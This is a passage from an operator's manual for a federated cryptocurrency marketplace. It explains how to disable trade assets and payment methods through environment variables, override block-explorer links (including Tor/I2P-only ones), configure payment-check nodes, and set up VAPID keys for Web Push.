stream, feeds, the featured strip, order pages and lists), so your
node's records match its peers'. Hiding applies to every stored
order, so switching an asset off later also hides its older orders.
Orders in older blocks were rejected at handler time with
`reason: 'asset_disabled_on_instance'`, and stay so.

**Parser is tolerant** of whitespace, mixed case, and trailing
commas — write it however you like, the indexer normalizes
internally.  All of these produce the same `['USDT']` value:

```bash
MORPHIT_INDEXER_DISABLED_ASSETS="USDT"
MORPHIT_INDEXER_DISABLED_ASSETS="usdt"
MORPHIT_INDEXER_DISABLED_ASSETS=" USDT "
MORPHIT_INDEXER_DISABLED_ASSETS="USDT,"
```

Multi-coin examples:

```bash
# Refuse one specific asset
MORPHIT_INDEXER_DISABLED_ASSETS="USDT"

# Refuse USDC (operators preferring to avoid
# a Circle-custodial stablecoin)
MORPHIT_INDEXER_DISABLED_ASSETS="USDC"

# Refuse DAI (operators preferring to keep
# stablecoin exposure to USDT/USDC only; see ADR-0029)
MORPHIT_INDEXER_DISABLED_ASSETS="DAI"

# Refuse Bitcoin Cash (privacy-focused operators may prefer
# BTC + XMR only)
MORPHIT_INDEXER_DISABLED_ASSETS="BCH"

# Refuse Litecoin (some operators specialize in Bitcoin +
# privacy-coin trading without BTC-fork variants)
MORPHIT_INDEXER_DISABLED_ASSETS="LTC"

# Refuse Dash (operators preferring to limit the surface to
# Bitcoin-family chains without masternode-coordinated coins)
MORPHIT_INDEXER_DISABLED_ASSETS="DASH"

# Refuse Dogecoin (brand/audience choice for
# operators specializing in serious-money trading; see ADR-0030)
MORPHIT_INDEXER_DISABLED_ASSETS="DOGE"
# Refuse only ZEC trades:
MORPHIT_INDEXER_DISABLED_ASSETS="ZEC"
# Refuse only ARRR trades:
MORPHIT_INDEXER_DISABLED_ASSETS="ARRR"
# Refuse only DCR trades:
MORPHIT_INDEXER_DISABLED_ASSETS="DCR"
# Refuse only SOL trades:
MORPHIT_INDEXER_DISABLED_ASSETS="SOL"
# Refuse only ETH trades:
MORPHIT_INDEXER_DISABLED_ASSETS="ETH"
# Refuse only XRP trades:
MORPHIT_INDEXER_DISABLED_ASSETS="XRP"
# Refuse only ECX (eCash) trades:
MORPHIT_INDEXER_DISABLED_ASSETS="ECX"
# Refuse the Graphene coins (Hive, Steem, BitShares):
MORPHIT_INDEXER_DISABLED_ASSETS="HIVE,STEEM,BTS"
# Refuse BARTER (the goods/services "asset"; e.g. a
# crypto-only instance that doesn't want off-platform barter listings):
MORPHIT_INDEXER_DISABLED_ASSETS="BARTER"

# Refuse two assets (any future stablecoin additions)
MORPHIT_INDEXER_DISABLED_ASSETS="USDT,DAI"

# Refuse three or more
MORPHIT_INDEXER_DISABLED_ASSETS="USDT,DAI,USDC"

# Refuse BCH AND USDT (focus on every other Category-B asset
# plus BTC/XMR/BLURT)
MORPHIT_INDEXER_DISABLED_ASSETS="BCH,USDT"

# Refuse the four older Bitcoin-derived coins (still keeps BTC +
# XMR + BLURT + USDT + USDC + DAI + ZEC + ARRR + DCR + SOL + ETH +
# XRP + ECX + HIVE + STEEM + BTS enabled)
MORPHIT_INDEXER_DISABLED_ASSETS="BCH,LTC,DASH,DOGE"
# Refuse all centralized + partly-centralized stablecoins (privacy-pure operator stance: BTC/XMR/BLURT/BCH/LTC/DASH/DOGE/ZEC/ARRR/DCR/SOL/ETH/XRP/ECX/HIVE/STEEM/BTS only)
MORPHIT_INDEXER_DISABLED_ASSETS="USDT,USDC,DAI"

# Refuse everything that isn't BLURT + XMR + BTC (all 17
# Category-B trade-only assets disabled — keeps only the three
# Category-A fee-payable assets)
MORPHIT_INDEXER_DISABLED_ASSETS="USDT,USDC,DAI,BCH,LTC,DASH,DOGE,ZEC,ARRR,DCR,SOL,ETH,XRP,ECX,HIVE,STEEM,BTS"

# Whitespace-tolerant — same result as above
MORPHIT_INDEXER_DISABLED_ASSETS="USDT, DAI, USDC"

# Accept everything (default — same as omitting the var)
MORPHIT_INDEXER_DISABLED_ASSETS=""
```

**Federation semantics:** disabling an asset is OPERATOR-level,
not user-level.  Orders for a disabled asset are hidden from your
instance's pages, whichever instance they were posted through;
peer instances that have not disabled it still show them (from
2026-11-01 every instance also stores them, so all agree on
trades, reviews and bids).  Users who prefer an instance that
supports the asset switch to a different Morphit operator —
federation is the point.

**Do NOT disable Category-A (fee-payable) assets — BTC, XMR,
BLURT.**  The wizard step 13 cannot offer this (the
Category-B filter excludes them).  An operator manually editing
the env file to set `MORPHIT_INDEXER_DISABLED_ASSETS="BLURT"`
or similar will create a weird state: trading in that asset is
disabled, but listing-fee payments in that asset still work
(fee_method enum is independent of asset registry per Memory
#23).  Don't do this.  If you genuinely don't want to trade
BTC/XMR/BLURT, you're running a different product — start by
opening an issue describing what you actually want.

**Why the canonical morphit.io ships with USDT enabled:** active
traders find dollar-stable assets useful for parking value
between trades, and the canonical operator's stance is to
support that use case.  Operators with different focuses
(privacy-pure, XMR-only, BTC-and-BLURT-only, etc.) override.
The federated marketplace keeps trading; users self-route to
the instance whose asset list matches their preferences.

The parser tolerance is pinned in CI by
`apps/indexer/scripts/disabled-assets-parse-smoke.ts` (12
scenarios covering empty, one coin, multi-coin, whitespace,
case, leading/trailing commas, double commas, etc.) so future
refactors can't accidentally break the multi-coin form.

Two rules define this knob's posture: listing fees are paid
only in BLURT, BTC or XMR, and every new asset is on by
default with an operator override.  See `docs/adr/0023-usdt-multi-network.md`
for the full design.

### Frontend surfaces showing your instance's disabled-assets list

The `MORPHIT_INDEXER_DISABLED_ASSETS` value flows through the
indexer's `/v1/instance` endpoint as the `disabled_assets` field
(an uppercase-tickers JSON array, e.g. `["USDT"]` or
`["USDT","DAI"]`).  Two frontend pages surface this to users:

- **`/about-this-instance`** renders a "This instance's asset
  policy" section that shows the current disabled-assets list.
  Empty array → emerald "None — this instance accepts every
  tradable asset"; populated → "USDT (disabled on this instance:
  not offered here, and its orders are not shown here)".  The
  federation note in the same panel says the same as the indexer
  does: orders for a disabled asset are not shown on this
  instance, including orders posted on other instances, and
  instances that offer that asset still show them.  The
  payment-method panel next to it says the same for an order whose
  payment methods are all disabled here.
- **`/run-a-node`** carries a "Your instance, your asset policy"
  panel explaining the env var to prospective operators with
  three pillars (default-on, opt-out env var, federation stays
  intact) and a pointer back to this section of OPERATIONS.md.

The `/operators` page does NOT yet surface peer-instance
disabled-assets badges — that's deferred to a follow-on Part
(needs a v33 schema migration to cache `disabled_assets` per
peer in the `known_instances` table + a federation-probe
handler extension).  Until then, users can check each peer's
own `/about-this-instance` to see its stance.  Backlog §A
"Federation-probe extension for peer-instance asset stance"
tracks this deferral.

If you change `MORPHIT_INDEXER_DISABLED_ASSETS` after deploy,
clients will see the new value at most 5 minutes later (the
`/v1/instance` response carries `Cache-Control: public,
max-age=300`).  Restart the indexer service for the env-var
change to take effect; the cache header is the only delay
between restart and full propagation to all browsers.

### Explorer links on a hidden site (v1.21.15)

A page opened on your `.onion`, `.i2p` or `.loki` address never links a
payment to a clearnet block explorer. It links only to explorers that are
Tor or I2P services themselves, built into Morphit
(`apps/web/src/lib/explorer/hiddenExplorers.ts`):

| Page | Explorers offered, best first |
|---|---|
| `.onion` | the Tor list |
| `.i2p` | the I2P list (Bitcoin, Monero), then the Tor list |
| `.loki` | the Tor list (no Lokinet explorers are known) |
| clearnet | unchanged: the clearnet lists and your overrides |

The Tor list: for Bitcoin, mempool.space, Blockstream, mempool.emzy.de,
Foundation and Cake Wallet onions, then Blockchair and 3xpl; for Monero,
xmr.mx and P2Pool.io's explorer, then Blockchair and 3xpl; for every other
coin and token network, Blockchair's and 3xpl's onions (3xpl first for
Zcash). Decred and Pirate Chain have no working Tor or I2P explorer, so a
hidden page shows no link for them (the transaction id stays on the page to
copy), and no "check on blocks.blurtwallet.com" link either. Every address
was opened in Tor Browser / an I2P browser before it was added.

Your `MORPHIT_FRONTEND_*_CHAT_LINK_URL` overrides still apply, each on the
pages that can open it: on the clearnet site an override to a clearnet
explorer (a `.onion` / `.i2p` one is skipped there — a clearnet browser cannot
open it); on a `.onion` or `.loki` page one to a Tor v3 onion; on an `.i2p`
page one to an I2P or a Tor v3 onion explorer. Otherwise the built-in list
applies. An
override may use plain `http://` only for a Tor v3 `.onion` or an `.i2p`
host (the hidden network encrypts the connection, and hidden explorers serve
http); everything else must be `https://`:

```bash
MORPHIT_FRONTEND_BTC_CHAT_LINK_URL="http://<your-56-character-address>.onion/tx/{txid}"
```

### Per-network explorer URL overrides (USDT only)

USDT is Morphit's first multi-network asset (ERC-20, TRC-20,
SPL, BEP-20).  Each network has a bundled-default explorer URL
template (etherscan.io for ERC-20, tronscan.org for TRC-20,
solscan.io for SPL, bscscan.com for BEP-20).  Operators
running self-hosted alternatives override per-network via
frontend env vars exposed in the instance config payload.

Operator-config example for a privacy-conscious operator:

```bash
# Override all four — point at self-hosted instances
MORPHIT_FRONTEND_USDT_ERC20_CHAT_LINK_URL="https://my-self-hosted-blockscout.example.org/tx/{txid}"
MORPHIT_FRONTEND_USDT_TRC20_CHAT_LINK_URL="https://my-self-hosted-tron.example.org/#/transaction/{txid}"
MORPHIT_FRONTEND_USDT_SPL_CHAT_LINK_URL="https://my-self-hosted-solana.example.org/tx/{txid}"
MORPHIT_FRONTEND_USDT_BEP20_CHAT_LINK_URL="https://my-self-hosted-bsc.example.org/tx/{txid}"
```

`{txid}` is the placeholder substituted at render time with
the lowercased transaction ID.  SPL txids are base58 and
case-preserved; the others are hex and lowercased.

If you choose to disable USDT instance-wide via
`MORPHIT_INDEXER_DISABLED_ASSETS=USDT`, the per-network
explorer config has no effect on your instance.

### BCH chat-link explorer URL override

BCH is single-network (mainnet only), so there's just one
explorer URL to think about.  Like the BTC and XMR chat-link
URLs (`MORPHIT_FRONTEND_BTC_CHAT_LINK_URL`,
`MORPHIT_FRONTEND_XMR_CHAT_LINK_URL`), the BCH override is a
single env var:

```bash
# Default (bundled) — operators don't need to set anything to
# get this behavior:
# MORPHIT_FRONTEND_BCH_CHAT_LINK_URL="https://blockchair.com/bitcoin-cash/transaction/{txid}"

# Override to a self-hosted or alternative explorer:
MORPHIT_FRONTEND_BCH_CHAT_LINK_URL="https://my-self-hosted-bch-explorer.example.org/tx/{txid}"
```

`{txid}` is the placeholder substituted at render time with the
lowercased transaction ID (BCH txids are hex like BTC).
Validation: must be `https://` (or `http://` to a Tor v3 `.onion` / `.i2p`
host), must contain literal `{txid}`,
must parse as a URL after substitution.  An invalid template
fails indexer startup with a clear error message rather than
silently shipping a broken link.

Alternative BCH explorers operators can point at — surveyed at
time:
- https://blockchair.com/bitcoin-cash (bundled default)
- https://www.blockchain.com/explorer
- https://bitinfocharts.com/bitcoin%20cash/explorer/
- https://bchexplorer.info/
- https://www.oklink.com/bch
- https://bch.tokenview.io/
- https://blockexplorer.one/bitcoin-cash/mainnet
- https://explorer.cloverpool.com/bch

The ops-cli wizard step 12 (Chat-link external explorer URLs)
asks for the BCH URL after BTC and XMR with the same
probe-reachability check that the BTC and XMR URLs get.

If you choose to disable BCH instance-wide via
`MORPHIT_INDEXER_DISABLED_ASSETS=BCH`, the chat-link config
has no effect on your instance.

### LTC chat-link explorer URL override

LTC is single-network (mainnet only), so there's just one
explorer URL to think about.  Same shape as BTC/XMR/BCH:

```bash
# Default (bundled) — operators don't need to set anything to
# get this behavior:
# MORPHIT_FRONTEND_LTC_CHAT_LINK_URL="https://litecoinspace.org/tx/{txid}"

# Override to a self-hosted or alternative explorer:
MORPHIT_FRONTEND_LTC_CHAT_LINK_URL="https://my-self-hosted-ltc-explorer.example.org/tx/{txid}"
```

`{txid}` is the placeholder substituted at render time with the
lowercased transaction ID (LTC txids are hex like BTC).
Validation: must be `https://` (or `http://` to a Tor v3 `.onion` / `.i2p`
host), must contain literal `{txid}`,
must parse as a URL after substitution.  Invalid templates
fail indexer startup with a clear error message.

Alternative LTC explorers operators can point at — surveyed at
time:
- https://litecoinspace.org (bundled default — community-led,
  mempool.space-style, no JS tracking, open-source)
- https://blockchair.com/litecoin
- https://www.oklink.com/litecoin
- https://bitinfocharts.com/litecoin/explorer/
- https://chain.so/LTC
- https://blockexplorer.one/litecoin/mainnet
- https://ltc.tokenview.io/

The ops-cli wizard step 12 (Chat-link external explorer URLs)
asks for the LTC URL after BTC, XMR, and BCH with the same
probe-reachability check that the others get.

If you choose to disable LTC instance-wide via
`MORPHIT_INDEXER_DISABLED_ASSETS=LTC`, the chat-link config
has no effect on your instance.

### DASH chat-link explorer URL override

DASH is single-network (mainnet only), so there's just one
explorer URL to think about.  Same shape as BTC/XMR/BCH/LTC:

```bash
# Default (bundled) — operators don't need to set anything to
# get this behavior:
# MORPHIT_FRONTEND_DASH_CHAT_LINK_URL="https://insight.dash.org/insight/tx/{txid}"

# Override to a self-hosted or alternative explorer:
MORPHIT_FRONTEND_DASH_CHAT_LINK_URL="https://my-self-hosted-dash-explorer.example.org/tx/{txid}"
```

`{txid}` is the placeholder substituted at render time with the
lowercased transaction ID (DASH txids are hex like BTC).
Validation: must be `https://` (or `http://` to a Tor v3 `.onion` / `.i2p`
host), must contain literal `{txid}`,
must parse as a URL after substitution.  Invalid templates
fail indexer startup with a clear error message.

Alternative DASH explorers operators can point at — surveyed at
time:
- https://insight.dash.org/insight/ (bundled default — official
  Dash project, community-led, open-source, no third-party ads)
- https://explorer.dash.org/insight/
- https://blockchair.com/dash
- https://chainz.cryptoid.info/dash/
- https://www.oklink.com/dash
- https://bitinfocharts.com/dash/explorer/
- https://blockexplorer.one/dash/mainnet
- https://www.blockchain.com/explorer/assets/dash
- https://dash.tokenview.io/

The ops-cli wizard step 12 (Chat-link external explorer URLs)
asks for the DASH URL after BTC, XMR, BCH, and LTC with the same
probe-reachability check that the others get.

If you choose to disable DASH instance-wide via
`MORPHIT_INDEXER_DISABLED_ASSETS=DASH`, the chat-link config
has no effect on your instance.

### Single-network chat-link explorer URL overrides for the other coins

Each coin listed below shares the same single-network, single-URL
shape as the BCH/LTC/DASH sections above.  The pattern is:

```bash
# Default (bundled — operators don't set anything to get this)
# MORPHIT_FRONTEND_<TICKER>_CHAT_LINK_URL="<bundled-explorer>/{txid}"

# Override to self-hosted or alternative explorer:
MORPHIT_FRONTEND_<TICKER>_CHAT_LINK_URL="https://my-explorer.example.org/tx/{txid}"
```

`{txid}` is the placeholder substituted at render time with the
lowercased transaction ID.  Validation: must be `https://` (or
`http://` to a Tor v3 `.onion` / `.i2p` host), must contain literal `{txid}`, must parse as a URL after substitution.
Invalid templates fail indexer startup with a clear error.

The ops-cli `morphit-ops init` wizard step 12 (Chat-link external
explorer URLs) walks through the chat-link explorer override of
every single-network coin, in canonical asset-registry order
(BTC → XMR → BCH → LTC → DASH → DOGE → ZEC → ARRR → DCR → SOL →
ETH → XRP → ECX → HIVE → STEEM → BTS), each with the same probe-reachability check — except an
`.onion` / `.i2p` / `.loki` one, which is never probed from the server (that
would hand the name to its resolver; v1.21.15), and no probe follows a redirect
to such a host.

Bundled defaults + alternative-explorer surveys at addition time:

- **DOGE** (`MORPHIT_FRONTEND_DOGE_CHAT_LINK_URL`) — bundled `https://blockchair.com/dogecoin/transaction/{txid}` (chosen from a 9-explorer survey: dogechain.info, blockchair.com/dogecoin, bitinfocharts.com/dogecoin, live.blockcypher.com/doge, blockexplorer.one/dogecoin/mainnet, blockchain.com/explorer/assets/doge, sochain.com/DOGE, chain.so/DOGE, oklink.com).  See ADR-0030.
- **ZEC** (`MORPHIT_FRONTEND_ZEC_CHAT_LINK_URL`) — bundled `https://mainnet.zcashexplorer.app/transactions/{txid}` (chosen for transparent+shielded coverage; see ADR-0031).  Note: shielded-only transactions don't expose data to ANY explorer by design — the chat link works for transparent payments and shows a privacy-respecting summary for shielded ones.
- **ARRR** (`MORPHIT_FRONTEND_ARRR_CHAT_LINK_URL`) — bundled `https://explorer.piratechain.com/tx/{txid}` (the official Pirate Chain explorer; all transactions on ARRR are shielded by construction, so the explorer shows only the proof-of-inclusion summary — no amount or recipient info ever leaks).  See ADR-0032.
- **DCR** (`MORPHIT_FRONTEND_DCR_CHAT_LINK_URL`) — bundled `https://dcrdata.decred.org/tx/{txid}` (the official Decred dcrdata explorer; see ADR-0033).
- **SOL** (`MORPHIT_FRONTEND_SOL_CHAT_LINK_URL`) — bundled `https://explorer.solana.com/tx/{txid}` (the official Solana project explorer; chosen from a 5-explorer survey).  See ADR-0034.
- **ETH** (`MORPHIT_FRONTEND_ETH_CHAT_LINK_URL`) — bundled `https://eth.blockscout.com/tx/{txid}` (chosen for being an open-source non-aggregator project explorer with no SQL trackers; alternatives surveyed: etherscan.io, ethplorer.io, beaconcha.in/block-explorer).  See ADR-0035.
- **XRP** (`MORPHIT_FRONTEND_XRP_CHAT_LINK_URL`) — bundled `https://livenet.xrpl.org/transactions/{txid}` (the official XRP Ledger Foundation explorer — a non-profit organization; chosen for the non-aggregator + non-Ripple-Labs criteria).  See ADR-0036.
- **ECX** (`MORPHIT_FRONTEND_ECX_CHAT_LINK_URL`) — bundled `https://explorer.ecash.com/tx/{txid}` (the eCash project's own mempool.space instance; `https://explorer.blockfab.org/tx/{txid}` is a second eCash explorer).  Point it only at an eCash explorer, never a Bitcoin one: eCash addresses and txids look exactly like Bitcoin's, and a payment replayed on Bitcoin has the same txid there.  No Tor or I2P eCash explorer is known, so a page opened over Tor or I2P shows no link for ECX unless you set a `.onion` / `.i2p` one here.  See ADR-0053.
- **HIVE** (`MORPHIT_FRONTEND_HIVE_CHAT_LINK_URL`) — bundled `https://hivescan.info/tx/{txid}` (the HAF block explorer run by Hive's core developers; `https://hivehub.dev/tx/{txid}`, `https://hive.ausbit.dev/tx/{txid}` and `https://ecosynthesizer.com/hive/transaction/{txid}` are the next choices).
- **STEEM** (`MORPHIT_FRONTEND_STEEM_CHAT_LINK_URL`) — bundled `https://steemscan.com/transaction/{txid}` (`https://ecosynthesizer.com/steem/trx/{txid}` and `https://steemblockexplorer.com/tx/{txid}` are the next choices; ecosynthesizer.com builds its Steem pages from the SteemWorld API, which was 20 days behind the chain on 9 November 2026).
- **BTS** (`MORPHIT_FRONTEND_BTS_CHAT_LINK_URL`) — bundled `https://www.bitshareschain.com/tx/{txid}` (no second BitShares explorer that opens a transaction by its id is known).  For all three, point it only at an explorer of that chain: Hive, Steem and BitShares (and Blurt) share the 40-hex transaction-id format, so another chain's explorer finds nothing or someone else's transaction.  No Tor or I2P explorer of these chains is known, so a page opened over Tor or I2P shows no link for them unless you set a `.onion` / `.i2p` one here.  See ADR-0054.

If you choose to disable any of these instance-wide via
`MORPHIT_INDEXER_DISABLED_ASSETS=<TICKER>`, the corresponding
chat-link config has no effect on your instance.

**v1.24.0 — HIVE and STEEM payments are checked in the chat**, as BTC and
XMR payments are: when the buyer records a payment with its transaction id,
the seller's screen asks your indexer (`/v1/payment-check`), which asks that
chain's API nodes and needs two operators to agree on the block and the
amount. Only a transfer carrying the memo of the seller's ask counts (the
account is the same in every trade; the chat adds a random memo to each ask,
as for BLURT). The payment counts as confirmed only once its block is irreversible
(a few seconds on Hive, about a minute on Steem). BTS payments are not
checked (the seller checks his wallet). The nodes asked:

- `MORPHIT_INDEXER_HIVE_PAYMENT_NODES` — HAfAH bases (plain GET JSON), by
  default `https://api.hive.blog/hafah-api`, `https://api.openhive.network/hafah-api`,
  `https://techcoderx.com/hafah-api`, `https://rpc.mahdiyari.info/hafah-api`
  and `https://hiveapi.actifit.io/hafah-api`.
- `MORPHIT_INDEXER_STEEM_PAYMENT_NODES` — JSON-RPC nodes, by default
  `https://api.steemit.com`, `https://api.justyy.com`, `https://api.steememory.com`,
  `https://api.moecki.online` and `https://api.pennsif.net`.

Comma-separated; set one empty to turn that coin's check off (its payments
then show "can't be checked right now", and the seller checks his wallet). If you
firewall the indexer's outbound traffic, allow these hosts. A Tor/I2P-only
indexer asks none of them (no hidden Hive or Steem node is known): there the
chat says after a few minutes that it can't check the payment, and the
seller checks his wallet.

### Schema migration v32

`apps/indexer/src/db/schema.sql` adds an `orders.asset_network
TEXT` column for multi-network assets.  Pre-Part-121 rows
have `asset_network IS NULL`, which is the correct value for
single-network assets too (BTC, XMR, BLURT, BCH, LTC, DASH, DOGE, ZEC, ARRR, DCR, SOL, ETH, XRP, ECX,
HIVE, STEEM, BTS all single-network; USDT, USDC, DAI multi-network; all
single-network assets write NULL).
USDT orders carry one of `'erc20'|'trc20'|'spl'|'bep20'`;
USDC orders carry one of `'erc20'|'spl'|'base'|'polygon'`;
DAI orders carry one of `'erc20'|'polygon'|'base'|'arbitrum'`.

The migration is idempotent (`ADD COLUMN IF NOT EXISTS`) and
applied automatically on indexer startup.  No operator action
required beyond the standard `npm run migrate` flow.

## Payment-method configuration

**Audience:** operators deciding which canonical payment methods
their instance offers — most commonly whether to allow **Barter**
(products/services, e.g. trading crypto for goods).

> **⚠ Two different "Barter" features — disable BOTH to fully opt out.**
> This section covers the barter **payment method** (`barter_goods`): a way
> for someone *selling a cryptocurrency* to also accept goods/services as
> payment. Since an earlier release there is ALSO a first-class barter **asset**
> (`BARTER`), where the goods/services *themselves* are the listing, priced
> in local currency and settled in a crypto the seller accepts. The asset is
> controlled separately under **"Trade-only asset configuration"** above with
> `MORPHIT_INDEXER_DISABLED_ASSETS="BARTER"`. If you want NO barter of any
> kind on your instance, disable BOTH: the `barter_goods` payment method
> here **and** the `BARTER` asset there.

This is the payment-method analogue of "Trade-only asset
configuration" above.  Every canonical payment method ships
ENABLED by default; an operator can turn any of them off so they
don't appear in the post-order payment picker or the orderbook
payment filter.

### How to set this (two paths)

**At install time:** the `morphit-ops init` wizard, step 14
"Payment-method policy", asks whether to offer Barter
(products/services) on your instance — the one method operators
most often disable.  Answering "no" writes `barter_goods` into the
`MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS=` line in
`morphit.config.env`.  To disable methods *other* than Barter, set
the env var directly (next).

**On a running instance:** edit
`MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS` in
`/opt/morphit/morphit.config.env` and restart the indexer
(`sudo systemctl restart morphit-indexer`).  Browsers see the change at
most 5 minutes after restart (the `/v1/instance` response carries
a 5-minute `Cache-Control` header).

### `MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS`

Comma-separated list of canonical payment-method **keys**,
**lowercase**.  Default empty (every canonical method is offered).
The parser tolerates whitespace, mixed case, and trailing commas.

```bash
# Offer everything (default — same as omitting the var)
MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS=""

# Money-only instance — no Barter
MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS="barter_goods"

# No PayPal
MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS="paypal"

# Disable several
MORPHIT_INDEXER_DISABLED_PAYMENT_METHODS="barter_goods,paypal,zelle"
```

### Canonical payment-method keys

These come from the canonical registry
(`apps/web/src/lib/payments/registry.ts`).  Use the **key**, not
the display name. Note the asymmetry: crypto "pay-with" methods
carry a `pay_` prefix; the online/bank methods do **not**
(`paypal`, not `pay_paypal`).

- **In person / by mail:** `barter_goods` (Barter —
  products/services), `cash_in_person`, `precious_metals`,
  `cash_by_mail`
- **Online / bank:** `airwallex`, `alipay`, `amazon_pay`,
  `apple_pay`, `bancontact`, `bitso`, `bizum`, `blik`,
  `brics_pay`, `cash_app`, `gcash`, `google_pay`, `ideal`,
  `interac_etransfer`, `klarna`, `mercado_pago`, `mir`, `mpesa`,
  `mtn_momo`, `oxxo_pay`, `payoneer`, `paypal`, `paytm`, `payu`,
  `pix`, `przelewy24`, `revolut`, `shaparak`, `shebapay`,
  `sofort`, `spei`, `square_cash`, `unionpay`, `venmo`,
  `wechat_pay`, `wise`, `zelle`
- **Crypto (pay-with):** `pay_btc`, `pay_xmr`, `pay_blurt`,
  `pay_bch`, `pay_ltc`, `pay_dash`, `pay_doge`, `pay_zec`,
  `pay_arrr`, `pay_dcr`, `pay_sol`, `pay_eth`, `pay_xrp`,
  `pay_usdt`, `pay_usdc`, `pay_dai`

Operator **additions** (your own region-specific methods added via
`morphit-ops payment-method add`) can't be disabled with this
knob — remove them with `morphit-ops payment-method remove`
instead.  This knob is for canonical methods only.

> **Interactive menu.** The "Manage payment methods" item in the
> `morphit-ops` main menu (and running `morphit-ops payment-method`
> with no subcommand) opens an interactive list/add/remove menu that
> prompts for each field and reuses the same on-chain add/remove
> paths — no need to remember the flag syntax above.

### Ingest + federation semantics

An order is affected only when **all** of its payment methods are
disabled; one that still offers at least one enabled method is
shown as-is. **From 2026-11-01 00:00 UTC (by the order's block
time; v1.21.18) such an order is hidden, not refused:** it is
stored like on every other instance and hidden from this
instance's pages, whichever instance it was posted through. Orders
in older blocks were rejected (`reason:
'payment_methods_all_disabled'`), and stay so. Like disabled assets, this is OPERATOR-scoped: peer instances
that have not disabled the methods still show such orders; on
yours, the picker and the orderbook filter also leave the
disabled methods out.

The parser tolerance is pinned in CI by
`apps/indexer/scripts/disabled-payment-methods-parse-smoke.ts` (12
scenarios), and the ingest gate by two scenarios in
`apps/indexer/scripts/order-handler-smoke.ts` (all-disabled →
reject; one-enabled-remaining → accepted).

## 42. Web Push notifications — VAPID setup and the push-sender worker

Morphit's notification system shipped its
in-tab channels (title-bar prefix, favicon canvas badge, PWA
App Badge, OS notifications via the Notification API, audio
cue, vibration cue) across phases 1–4.  Phase 3 — **Web Push**,
which delivers notifications even when the user's Morphit tab
is closed or their phone is locked — landed.

This section covers the operator-facing pieces: generating the
VAPID keypair, plugging it into your config, what the
push-sender worker does and how to monitor it, and the
privacy/security trade-offs you should be aware of.

### 42.0 Web Push on Tor-only / hidden-service instances (read first)

Web Push does **not** work on a plain hidden-service origin — and on a
maximum-privacy instance you would not want it to. Two independent reasons:

- **Browser secure-context rules.** Push needs a service worker, which browsers
  only register in a *secure context*. `http://<onion>` is a secure context only
  in Tor Browser (and Firefox behind a pref) — and Tor Browser *disables service
  workers* for fingerprinting resistance. `http://<b32>.i2p` is **not** treated
  as a secure context by any mainstream browser (there is no `.i2p` allowlist,
  unlike the one browsers added for `.onion`). So service-worker registration —
  and therefore Web Push — fails on both transports by default.
- **Web Push routes through clearnet push services.** A subscription registers
  the user's browser with Google FCM / Mozilla autopush, and the relay delivers
  through those third parties. That is antithetical to an anonymous `.onion` /
  `.i2p` session — you do not want your users' devices contacting FCM/Mozilla
  from a hidden-service visit.

**What you lose: nothing a privacy-first instance wants.** Web Push is only the
*tab-closed* tier. The always-on **ambient channels** — the title-bar unread
prefix and the favicon badge, driven by the same-origin chat-activity SSE
stream — deliver sub-second in-tab notifications over `.onion` and `.b32.i2p`
with no service worker, no secure context, and no third-party dependency. Live
chat (also SSE) is equally transport-agnostic. So Tor-only users get fast,
fully-anonymous chat and in-tab notification; only the tab-closed push tier is
absent, by design.

**VAPID subject on Tor-only.** The install still generates a VAPID keypair, but a
Tor-only node has no clearnet `https://` origin to use as the VAPID *subject*
(push services reject `http://.onion`). The Ansible default derives a `mailto:`
subject from your contact URL when that is a `mailto:`, else leaves it empty
(push cleanly disabled — never a domain-less `https://`). To enable push for the
edge cases where a browser *does* allow it (an HTTPS-fronted onion, or a browser
you have specifically configured), set
`MORPHIT_RELAY_VAPID_SUBJECT=mailto:you@example.com`.

### 42.1 What ships

| Component | Location | Purpose |
| --- | --- | --- |
| VAPID keygen | `scripts/generate-vapid-keys.sh` | Generate the operator's keypair once at install time |
| Schema v33 — `push_subscriptions` | `apps/indexer/src/db/schema.sql` | One row per (account, browser) pairing |
| Schema v33 — `push_pending` | same | Durable delivery queue (FIFO drain) |
| Subscribe endpoints | `apps/relay/src/api/push.ts` | `GET /v1/push/vapid-public-key`, `POST /v1/push/subscribe`, `POST /v1/push/unsubscribe` |
| Push-sender worker | `apps/relay/src/policy/pushSender.ts` | Drains `push_pending` every `MORPHIT_RELAY_PUSH_POLL_INTERVAL_MS` (default 2 s) |
| Indexer enqueue | per-handler in `apps/indexer/src/indexer/handlers/` | Each notify-worthy event writes a `push_pending` row |
| Review reminders (v1.24.14) | `apps/indexer/src/indexer/reviewReminders.ts` | Every 5 minutes: whoever finished a trade and has not rated gets one, at most twice |
| Service worker | `apps/web/src/service-worker.ts` | Decrypts pushes and shows OS notifications |
| Client subscribe | `apps/web/src/lib/notifications/push.ts` | `pushManager.subscribe()` + relay registration |
| UI | `NotificationSettings.svelte` | Subscribe / unsubscribe button + privacy radios |

### 42.2 Install — the VAPID keypair (generated by default)

Web Push (RFC 8292) requires the operator to hold a VAPID
keypair.  The public half identifies your instance to the
push service so it knows pushes from your relay are
legitimate.

**On by default.** The Ansible playbook generates this keypair
for you ONCE, the first time it runs, and writes it to
`/etc/morphit/relay-vapid.env` — which the relay unit sources
automatically if present.  So web push is live out of the box;
you don't have to do anything.  The generation is idempotent
(guarded by `creates:`): it is **never** re-run on a later
converge, because rotating the public key would invalidate every
existing subscription on your instance.  The VAPID subject
defaults to your instance's public origin (`https://<domain>`);
override it with `morphit_vapid_subject` in `group_vars/all.yml`
(e.g. `mailto:ops@your-domain.example`).  Set
`morphit_enable_web_push: false` to skip it.

If you installed by hand, generate the keypair once into the
same file the relay sources, then restart the relay:

```bash
# From the repo root, after `npm install`:
sudo bash scripts/generate-vapid-keys.sh --bare \
  --subject https://your-domain.example \
  | sudo tee /etc/morphit/relay-vapid.env >/dev/null
sudo chmod 640 /etc/morphit/relay-vapid.env
sudo systemctl restart morphit-relay
```

Run the script with no flags to get a human-readable version you
can paste into any env file instead (it prints the three lines
below with a placeholder subject):

```text
MORPHIT_RELAY_VAPID_PUBLIC_KEY=BH5ZK...   # ~88 chars
MORPHIT_RELAY_VAPID_PRIVATE_KEY=AzbhfY... # ~44 chars — TREAT AS SECRET
MORPHIT_RELAY_VAPID_SUBJECT=mailto:operator@your-domain.example
```

The subject MUST be either `mailto:<address>` or `https://<url>`
— it identifies you to the push services (FCM / autopush /
